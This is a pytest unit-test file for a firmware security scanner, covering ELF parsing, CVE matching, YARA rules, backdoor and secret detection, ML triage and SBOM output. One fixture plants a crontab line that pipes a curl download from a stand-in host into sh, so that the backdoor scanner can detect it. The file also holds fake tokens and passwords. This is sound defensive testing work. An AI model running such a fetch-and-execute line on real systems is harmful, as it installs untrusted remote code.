"""Comprehensive unit tests for AICUXORA 2027 modules M1-M9."""

from __future__ import annotations

import datetime
import gzip
import io
import os
import struct
import tarfile
import zipfile
from pathlib import Path

import pytest

from engine import (
    backdoor,
    binary_analyzer,
    correlator,
    cve_updater,
    extractor,
    ml_triage,
    sbom,
    scoring,
    secrets,
    vuln_scanner,
    yara_scanner,
)
from engine.models import (
    ExtractionResult,
    ExtractionStatus,
    Finding,
    FindingClassification,
    ModuleName,
    Severity,
)


def _make_minimal_elf(
    e_machine: int,
    elf_class: int = 2,
    little_endian: bool = True,
    e_type: int = 2,
    wx_section: bool = False,
) -> bytes:
    """Build a syntactically valid minimal ELF32/ELF64 binary for cross-arch parser tests."""
    endian = "<" if little_endian else ">"
    ei_data = 1 if little_endian else 2
    e_ident = b"\x7fELF" + bytes([elf_class, ei_data, 1, 0]) + b"\x00" * 8

    if elf_class == 2:
        # ELF64 header (64 bytes) + 1 PT_GNU_STACK phdr (56 bytes) + 2 shdrs (null + .text/.shstrtab)
        shstrtab = b"\x00.text\x00.shstrtab\x00"
        ehdr_size = 64
        phoff = ehdr_size
        phentsize = 56
        phnum = 1
        text_off = phoff + phentsize
        text_bytes = b"\x90" * 32
        shstr_off = text_off + len(text_bytes)
        shoff = shstr_off + len(shstrtab)
        shentsize = 64
        shnum = 3

        ehdr = e_ident + struct.pack(
            f"{endian}HHIQQQIHHHHHH",
            e_type, e_machine, 1, 0x401000, phoff, shoff, 0,
            ehdr_size, phentsize, phnum, shentsize, shnum, 2,
        )
        # PT_GNU_STACK = 0x6474e551, flags = RW (6) => NX enabled
        phdr = struct.pack(f"{endian}IIQQQQQQ", 0x6474E551, 6, 0, 0, 0, 0, 0, 16)
        sh_null = b"\x00" * 64
        text_flags = (0x1 | 0x2 | 0x4) if wx_section else (0x2 | 0x4)
        sh_text = struct.pack(
            f"{endian}IIQQQQIIQQ",
            1, 1, text_flags, 0x401000, text_off, len(text_bytes), 0, 0, 16, 0,
        )
        sh_str = struct.pack(
            f"{endian}IIQQQQIIQQ",
            7, 3, 0, 0, shstr_off, len(shstrtab), 0, 0, 1, 0,
        )
        return ehdr + phdr + text_bytes + shstrtab + sh_null + sh_text + sh_str
    else:
        # ELF32 header (52 bytes) + 1 PT_GNU_STACK phdr (32 bytes)
        ehdr_size = 52
        phoff = ehdr_size
        phentsize = 32
        ehdr = e_ident + struct.pack(
            f"{endian}HHIIIIIHHHHHH",
            e_type, e_machine, 1, 0x08048000, phoff, 0, 0,
            ehdr_size, phentsize, 1, 40, 0, 0,
        )
        phdr = struct.pack(f"{endian}IIIIIIII", 0x6474E551, 0, 0, 0, 0, 0, 7, 4)  # RWX stack => NX disabled
        return ehdr + phdr


def _build_cpio_newc(entries: list[tuple[str, bytes, int]]) -> bytes:
    """Build a valid SVR4 newc CPIO archive in memory."""
    out = bytearray()
    ino = 1
    for name, content, mode in entries:
        name_b = name.encode("utf-8") + b"\x00"
        hdr = (
            f"070701{ino:08x}{mode:08x}000000000000000000000001"
            f"00000000{len(content):08x}00000000000000000000000000000000"
            f"{len(name_b):08x}00000000"
        ).encode("ascii")
        out.extend(hdr)
        out.extend(name_b)
        while len(out) % 4 != 0:
            out.append(0)
        out.extend(content)
        while len(out) % 4 != 0:
            out.append(0)
        ino += 1
    trailer_name = b"TRAILER!!!\x00"
    hdr = (
        f"070701000000000000000000000000000000000000000001"
        f"000000000000000000000000000000000000000000000000"
        f"{len(trailer_name):08x}00000000"
    ).encode("ascii")
    out.extend(hdr + trailer_name)
    while len(out) % 4 != 0:
        out.append(0)
    return bytes(out)


def test_firmware_format_and_signature_identification(tmp_path: Path) -> None:
    sq = tmp_path / "fw.sqsh"
    sq.write_bytes(b"hsqs" + b"\x00" * 100 + b"U-Boot 2020.04-openwrt\x00Linux version 5.4.120 (gcc)")
    assert extractor.identify_firmware_format(sq) == "squashfs"
    sigs, bootloader, kernel = extractor.scan_firmware_signatures(sq)
    assert any("SquashFS" in s["type"] for s in sigs)
    assert bootloader and "U-Boot" in bootloader
    assert kernel and kernel["version"] == "5.4.120"

    ext_img = tmp_path / "root.ext4"
    ext_img.write_bytes(b"\x00" * 1080 + b"\x53\xef" + b"\x00" * 100)
    assert extractor.identify_firmware_format(ext_img) == "ext_fs"


def test_cpio_and_nested_gzip_extraction(tmp_path: Path) -> None:
    cpio_bytes = _build_cpio_newc(
        [
            ("etc", b"", 0o040755),
            ("bin", b"", 0o040755),
            ("etc/passwd", b"root:x:0:0:root:/root:/bin/sh\n", 0o100644),
            ("bin/busybox", _make_minimal_elf(40, elf_class=1, little_endian=True), 0o100755),
        ]
    )
    gz_path = tmp_path / "initramfs.cpio.gz"
    with gzip.open(gz_path, "wb") as gz:
        gz.write(cpio_bytes)

    result = extractor.extract(str(gz_path), str(tmp_path / "out"))
    assert result.status == ExtractionStatus.EXTRACTED.value
    assert result.rootfs_path is not None
    assert result.arch == "ARM"
    assert "/etc/passwd" in result.file_list
    assert "/bin/busybox" in result.file_list


def test_multi_arch_elf_parsing_and_hardening(tmp_path: Path) -> None:
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)
    (rootfs / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/sh\n", encoding="utf-8")

    arch_cases = [
        ("arm_bin", 40, 1, True, "ARM"),
        ("arm64_bin", 183, 2, True, "ARM64"),
        ("mips_be_bin", 8, 1, False, "MIPS"),
        ("mips_le_bin", 8, 1, True, "MIPSEL"),
        ("x86_bin", 3, 1, True, "x86"),
        ("x86_64_bin", 62, 2, True, "x86_64"),
        ("ppc_bin", 20, 1, False, "PowerPC"),
    ]
    for name, mach, cls, le, expected_arch in arch_cases:
        p = rootfs / "bin" / name
        p.write_bytes(_make_minimal_elf(mach, elf_class=cls, little_endian=le, wx_section=(name == "arm64_bin")))
        parsed = binary_analyzer.elf_parser.parse_elf(f"/bin/{name}", p)
        assert parsed is not None
        assert parsed.arch == expected_arch

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    findings, reports, agg = binary_analyzer.analyze_firmware_binaries(extraction)
    assert agg["total_elf_binaries_analyzed"] == 7
    assert any(f.type == "executable_writable_memory" and f.file == "/bin/arm64_bin" for f in findings)
    assert any(f.type == "missing_binary_hardening" for f in findings)


def test_scalable_elf_analysis_exceeds_50_binaries_and_reports_coverage(tmp_path: Path) -> None:
    """Regression: ELF analysis must analyze >50 binaries, prioritize daemons, and report truncation transparently."""
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc").mkdir(parents=True)
    (rootfs / "usr" / "sbin").mkdir(parents=True)
    (rootfs / "usr" / "bin").mkdir(parents=True)
    (rootfs / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/sh\n", encoding="utf-8")

    # Create 65 distinct ARM and MIPS ELF binaries (each uniquely padded so SHA-256 differs)
    for i in range(60):
        mach = 40 if i % 2 == 0 else 8
        blob = _make_minimal_elf(mach, elf_class=1, little_endian=True) + f"unique_bin_{i:03d}".encode()
        (rootfs / "usr" / "bin" / f"app_{i:03d}").write_bytes(blob)

    # Late-alphabet critical daemons that the old alphabetical 50-binary cap would skip!
    for daemon in ("uhttpd", "telnetd", "sshd", "miniupnpd", "pppd"):
        blob = _make_minimal_elf(8, elf_class=1, little_endian=False) + f"daemon_{daemon}".encode()
        (rootfs / "usr" / "sbin" / daemon).write_bytes(blob)

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))

    # Default cap (500) analyzes ALL 65 unique binaries with 100% coverage
    _, reports_all, agg_all = binary_analyzer.analyze_firmware_binaries(extraction)
    assert agg_all["unique_elf_binaries_found"] == 65
    assert agg_all["total_elf_binaries_analyzed"] == 65
    assert agg_all["coverage_pct"] == 100.0
    assert agg_all["truncated"] is False

    # Tight cap (20) must prioritize critical daemons first AND emit an explicit coverage notice (never silent!)
    f_cap, reports_cap, agg_cap = binary_analyzer.analyze_firmware_binaries(extraction, max_binaries=20)
    analyzed_files = {r["file"] for r in reports_cap}
    assert "/usr/sbin/uhttpd" in analyzed_files
    assert "/usr/sbin/telnetd" in analyzed_files
    assert agg_cap["truncated"] is True
    assert agg_cap["skipped_count"] == 45
    assert any(f.type == "binary_analysis_coverage_limit" for f in f_cap)


def test_function_analyzer_context_differentiation() -> None:
    from engine.binary_analyzer.elf_parser import ELFAnalysis
    from engine.binary_analyzer.function_analyzer import analyze_functions

    # Bare strcpy/system without network imports must NOT be emitted as confirmed_vulnerability
    bare = ELFAnalysis(
        file="/bin/tool",
        abs_path="/bin/tool",
        size_bytes=4096,
        imported_functions=["strcpy", "system"],
    )
    _, f_bare = analyze_functions(bare, {"nx": True, "canary": True})
    assert all(f.classification != FindingClassification.CONFIRMED_VULNERABILITY.value for f in f_bare)

    # Network + system -> requires_verification (NOT confirmed_vulnerability)
    net_cmd = ELFAnalysis(
        file="/usr/sbin/httpd",
        abs_path="/usr/sbin/httpd",
        size_bytes=8192,
        imported_functions=["socket", "recv", "system", "strcpy"],
    )
    _, f_net = analyze_functions(net_cmd, {"nx": False, "canary": False})
    assert any(f.type == "network_command_exec_surface" and f.needs_verification for f in f_net)
    assert all(f.classification != FindingClassification.CONFIRMED_VULNERABILITY.value for f in f_net)


def test_cve_opkg_manifest_and_backport_awareness(tmp_path: Path) -> None:
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)
    (rootfs / "usr" / "lib" / "opkg").mkdir(parents=True)
    (rootfs / "usr" / "lib" / "opkg" / "status").write_text(
        "Package: libopenssl\n"
        "Version: 1.0.2o-r2\n"
        "Architecture: mips_24kc\n"
        "License: OpenSSL\n\n"
        "Package: dnsmasq\n"
        "Version: 2.80\n"
        "Architecture: mips_24kc\n\n",
        encoding="utf-8",
    )

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    findings, components = vuln_scanner.scan_with_inventory(extraction)
    by_name = {c.name: c for c in components}
    assert "openssl" in by_name and by_name["openssl"].license == "OpenSSL"
    assert by_name["openssl"].package_release == "1.0.2o-r2"

    # Vendor revision suffix (-r2) should mark findings as requiring backport verification
    ssl_findings = [f for f in findings if f.cve == "CVE-2018-0732"]
    assert ssl_findings and ssl_findings[0].needs_verification is True
    assert ssl_findings[0].classification == FindingClassification.REQUIRES_VERIFICATION.value

    db_info = cve_updater.get_cve_db_info()
    assert db_info["valid"] is True and db_info["cve_count"] >= 20


def test_cve_shared_library_abi_filenames_do_not_cause_false_positives(tmp_path: Path) -> None:
    """Regression: SONAME/ABI versions in .so filenames must NEVER trigger false-positive CVEs."""
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc").mkdir(parents=True)
    (rootfs / "usr" / "lib").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)
    (rootfs / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/sh\n", encoding="utf-8")

    # Modern patched libraries whose ABI filenames previously caused false positives
    (rootfs / "usr" / "lib" / "libcurl.so.4.8.0").write_bytes(b"\x00libcurl/8.5.0\x00")
    (rootfs / "usr" / "lib" / "libsqlite3.so.0.8.6").write_bytes(b"\x00no-version-string\x00")
    (rootfs / "usr" / "lib" / "libssl.so.1.1").write_bytes(b"\x00OpenSSL 1.1.1w  11 Sep 2023\x00")
    (rootfs / "usr" / "lib" / "libssh.so.4.8.7").write_bytes(b"\x00no-version-string\x00")

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    findings, components = vuln_scanner.scan_with_inventory(extraction, include_elf_hardening=False)

    # Zero false-positive CVEs!
    assert findings == [], f"Unexpected false-positive CVEs: {[(f.cve, f.title, f.evidence) for f in findings]}"
    comp_map = {c.name: c for c in components}
    assert comp_map["curl"].version == "8.5.0"
    assert comp_map["openssl"].version == "1.1.1w"
    # ABI-only libraries tracked in inventory with version=None (not bogus 0.8.6 or 4.8.7)
    assert comp_map["sqlite"].version is None and comp_map["sqlite"].detection_method == "shared_library_abi"
    assert comp_map["libssh"].version is None and comp_map["libssh"].detection_method == "shared_library_abi"


def test_yara_scanner_and_group_management(tmp_path: Path) -> None:
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)
    (rootfs / "etc" / "nginx.conf").write_text("ssl_protocols SSLv3 TLSv1.0;\n", encoding="utf-8")
    (rootfs / "etc" / "debug.conf").write_text("uart_debug_mode=1\n", encoding="utf-8")

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    all_yara = yara_scanner.scan(extraction)
    assert any("Weak TLS Protocol" in f.title for f in all_yara)
    assert any("Debug Server" in f.title for f in all_yara)

    disabled = yara_scanner.scan(extraction, disabled_groups={"09_crypto_weaknesses"})
    assert not any("Weak TLS Protocol" in f.title for f in disabled)
    assert any("Debug Server" in f.title for f in disabled)


def test_backdoor_permissions_persistence_and_ip_context(tmp_path: Path) -> None:
    # Build tar with world-writable /etc/passwd and unexpected SUID binary
    tar_path = tmp_path / "fw.tar"
    with tarfile.open(tar_path, "w") as tf:
        def _add(name: str, data: bytes, mode: int) -> None:
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            info.mode = mode
            tf.addfile(info, io.BytesIO(data))

        _add("etc/passwd", b"root:x:0:0:root:/root:/bin/sh\n", 0o666)
        _add("etc/crontabs/root", b"* * * * * curl http://example.invalid/p.sh | sh\n", 0o644)
        _add("bin/custom_helper", b" benign dns 8.8.8.8 and private 192.168.1.1 ", 0o4755)

    extraction = extractor.extract(str(tar_path), str(tmp_path / "ext"))
    findings = backdoor.scan(extraction)
    types = {f.type for f in findings}
    assert "world_writable_sensitive_file" in types
    assert "unexpected_suid_binary" in types
    assert "suspicious_persistence" in types
    # Ordinary public DNS 8.8.8.8 and private IP must NOT trigger hardcoded_ip
    assert "hardcoded_ip" not in types


def test_secret_pem_validation_cert_checks_and_redaction(tmp_path: Path) -> None:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID

    rootfs = tmp_path / "rootfs"
    (rootfs / "etc" / "ssl").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)

    # 1. Harmless text mentioning PEM header without a real PEM key block must NOT trigger private_key
    (rootfs / "etc" / "readme.txt").write_text(
        'Documentation note: regex looks for "-----BEGIN RSA PRIVATE KEY-----" in configs.\n',
        encoding="utf-8",
    )

    # 2. Generate a real expired 1024-bit RSA X.509 cert at runtime for cryptographic verification
    key = rsa.generate_private_key(public_exponent=65537, key_size=1024)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "test-iot-device")])
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(datetime.datetime(2020, 1, 1, tzinfo=datetime.timezone.utc))
        .not_valid_after(datetime.datetime(2021, 1, 1, tzinfo=datetime.timezone.utc))
        .sign(key, hashes.SHA256())
    )
    (rootfs / "etc" / "ssl" / "device.crt").write_bytes(cert.public_bytes(serialization.Encoding.PEM))

    # 3. Secret token that MUST be redacted
    raw_token = "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
    (rootfs / "etc" / "app.conf").write_text(f"github_token={raw_token}\n", encoding="utf-8")

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    findings = secrets.scan(extraction)
    types = {f.type for f in findings}
    assert "private_key" not in types  # readme.txt was properly ignored!
    assert "expired_certificate" in types
    assert "weak_certificate_key" in types
    assert "api_token" in types
    # Strict redaction check: full raw token must NEVER appear in any finding evidence
    for f in findings:
        assert raw_token not in f.evidence


def test_secrets_ignore_config_syntax_paths_comments_and_code(tmp_path: Path) -> None:
    """Regression: ordinary config syntax, UCI key paths, comments, and code expressions are NOT secrets."""
    rootfs = tmp_path / "rootfs"
    (rootfs / "etc" / "config").mkdir(parents=True)
    (rootfs / "www" / "lua").mkdir(parents=True)
    (rootfs / "bin").mkdir(parents=True)

    # Non-wireless UCI config with `option key '/etc/uhttpd.key'` (previously false-positive wifi_credential)
    (rootfs / "etc" / "config" / "uhttpd").write_text(
        "config uhttpd 'main'\n"
        "    option cert '/etc/uhttpd.crt'\n"
        "    option key '/etc/uhttpd.key'\n"
        "#   admin_password=commented_out_secret\n",
        encoding="utf-8",
    )
    # Ordinary system config metadata & code expressions (previously false-positive confirmed_vulnerability)
    (rootfs / "etc" / "service.conf").write_text(
        "password_file=/etc/mosquitto/passwd\n"
        "password_path=/var/run/secret.dat\n"
        "password_hash=sha512\n"
        "require_password=enabled\n"
        "password_min_length=12\n"
        "secret_mode=plaintext\n",
        encoding="utf-8",
    )
    (rootfs / "www" / "lua" / "login.lua").write_text(
        "local password = luci.http.formvalue('pw')\n"
        "local api_key = request.headers['X-Key']\n"
        "passwd = $USER_PASS\n"
        "secret = this.secretField\n",
        encoding="utf-8",
    )
    # Actual Wi-Fi PSK in wireless config SHOULD be detected (redacted, needs_verification=True)
    (rootfs / "etc" / "config" / "wireless").write_text(
        "config wifi-iface 'default'\n"
        "    option encryption 'psk2'\n"
        "    option key 'MyRouterSecretPass99'\n",
        encoding="utf-8",
    )

    extraction = extractor.extract(str(rootfs), str(tmp_path / "ext"))
    findings = secrets.scan(extraction)
    # Only the real wireless PSK in /etc/config/wireless should match!
    assert len(findings) == 1, f"Unexpected secret findings: {[(f.file, f.type, f.evidence) for f in findings]}"
    assert findings[0].file == "/etc/config/wireless"
    assert findings[0].type == "wifi_credential"
    assert findings[0].needs_verification is True
    assert findings[0].classification != FindingClassification.CONFIRMED_VULNERABILITY.value
    assert "MyRouterSecretPass99" not in findings[0].evidence


def test_ml_triage_training_prediction_and_graceful_fallback(tmp_path: Path) -> None:
    # 1. Graceful fallback when no model exists
    no_model_findings, no_model_summary = ml_triage.triage_binaries(
        [{"file": "/bin/a", "size_bytes": 1000}],
        models_dir=tmp_path / "empty_models",
    )
    assert no_model_findings == []
    assert no_model_summary["status"] == "no_model_available"

    # 2. Train on synthetic feature matrix, persist versioned model, predict with explainability
    X = []
    y = []
    for i in range(12):
        # Benign-like vectors (low entropy, hardened, no cmd_exec)
        X.append([4.2 + i * 0.01, 1, 0, 0, 20, 2, 18, 6, 5.2, 4.1, 0, 3, 200, 12.0, 0, 0, 0, 0, 1, 4])
        y.append(0)
        # Suspicious-like vectors (high entropy, W+X, unhardened, net+cmd imports)
        X.append([5.1 + i * 0.01, 1, 0, 0, 85, 1, 8, 4, 7.8, 7.2, 2, 1, 30, 6.0, 8, 4, 5, 1, 0, 0])
        y.append(1)

    trained = ml_triage.train_and_select_model(X, y)
    assert trained["metrics"]["f1_score"] >= 0.8
    mgr = ml_triage.ModelManager(models_dir=tmp_path / "models")
    mgr.save_model(
        model=trained["model"],
        version="1.0.0-test",
        algorithm=trained["selected_name"],
        model_kind=trained["model_kind"],
        feature_names=trained["feature_names"],
        metrics=trained["metrics"],
        dataset_description="Unit test synthetic matrix",
        threshold=0.55,
    )

    test_report = {
        "file": "/usr/sbin/implant_test",
        "arch": "ARM",
        "elf_class": "ELF32",
        "endianness": "little",
        "size_bytes": 150000,
        "imported_count": 90,
        "exported_count": 1,
        "section_count": 8,
        "segment_count": 4,
        "max_section_entropy": 7.9,
        "shared_libraries": ["libc.so.6"],
        "has_debug_symbols": True,
        "is_stripped": False,
        "hardening": {"nx": False, "pie": False, "canary": False, "relro": "none", "wx_sections": [".text", ".data"]},
        "functions": {
            "network_imports": ["socket", "connect", "recv", "send", "bind", "listen", "accept", "sendto"],
            "command_exec_imports": ["system", "popen", "execve", "execl"],
            "unsafe_memory_imports": ["strcpy", "strcat", "sprintf", "gets", "scanf"],
        },
        "strings_stats": {"string_count": 25, "avg_length": 6.0},
        "_ml_raw": {"section_entropies": [7.9, 7.4], "wx_section_count": 2},
    }
    findings, summary = ml_triage.triage_binaries([test_report], models_dir=tmp_path / "models")
    assert summary["status"] == "completed"
    assert summary["flagged_count"] == 1
    assert len(findings) == 1
    assert findings[0].module == ModuleName.ML_TRIAGE.value
    assert len(summary["predictions"][0]["top_features"]) >= 1


def test_sbom_correlation_and_explainable_scoring(tmp_path: Path) -> None:
    mock_rootfs = Path(__file__).parent / "fixtures" / "mock_rootfs"
    extraction = extractor.extract(str(mock_rootfs), str(tmp_path))
    m2, comps = vuln_scanner.scan_with_inventory(extraction)
    m3 = yara_scanner.scan(extraction)
    m5 = backdoor.scan(extraction)
    m6 = secrets.scan(extraction)

    raw_all = m2 + m3 + m5 + m6
    correlated, dedup = correlator.correlate_findings(raw_all)
    assert dedup >= 1  # YARA + regex both hit device.key / xmhdipc / netcat and must be deduplicated
    assert len(correlated) < len(raw_all)

    summary = scoring.calculate_risk(correlated, deduplicate=False)
    assert summary.score >= 70
    assert len(summary.explanation) >= 2
    assert len(summary.prioritized_remediation) >= 3
    assert summary.module_contributions

    cdx = sbom.generate_cyclonedx_sbom(extraction, comps, correlated, firmware_filename="mock.bin", firmware_sha256="a" * 64)
    assert cdx["bomFormat"] == "CycloneDX"
    assert cdx["specVersion"] == "1.5"
    assert len(cdx["components"]) >= 4
    assert len(cdx["vulnerabilities"]) >= 3


def test_program_without_readable_version_is_listed_but_never_matched_to_cves(tmp_path: Path) -> None:
    rootfs = tmp_path / "rootfs"
    (rootfs / "bin").mkdir(parents=True)
    (rootfs / "usr" / "bin").mkdir(parents=True)
    (rootfs / "bin" / "busybox").write_bytes(_make_minimal_elf(40) + b"\x00BusyBox custom build\x00")
    # A text file with a program's name is not proof that the program is present
    (rootfs / "usr" / "bin" / "nginx").write_text("notes about nginx", encoding="utf-8")
    extraction = ExtractionResult(
        firmware_path=str(tmp_path / "fw.bin"),
        extract_dir=str(tmp_path),
        rootfs_path=str(rootfs),
        file_count=2,
        arch="ARM",
        status=ExtractionStatus.EXTRACTED.value,
    )

    findings, components = vuln_scanner.scan_with_inventory(extraction)

    assert [(c.name, c.version) for c in components] == [("busybox", None)]
    assert not [f for f in findings if f.cve]

    # A readable version replaces the presence-only entry
    (rootfs / "bin" / "busybox").write_bytes(_make_minimal_elf(40) + b"\x00BusyBox v1.36.1\x00")
    _, components = vuln_scanner.scan_with_inventory(extraction)
    assert [(c.name, c.version) for c in components] == [("busybox", "1.36.1")]
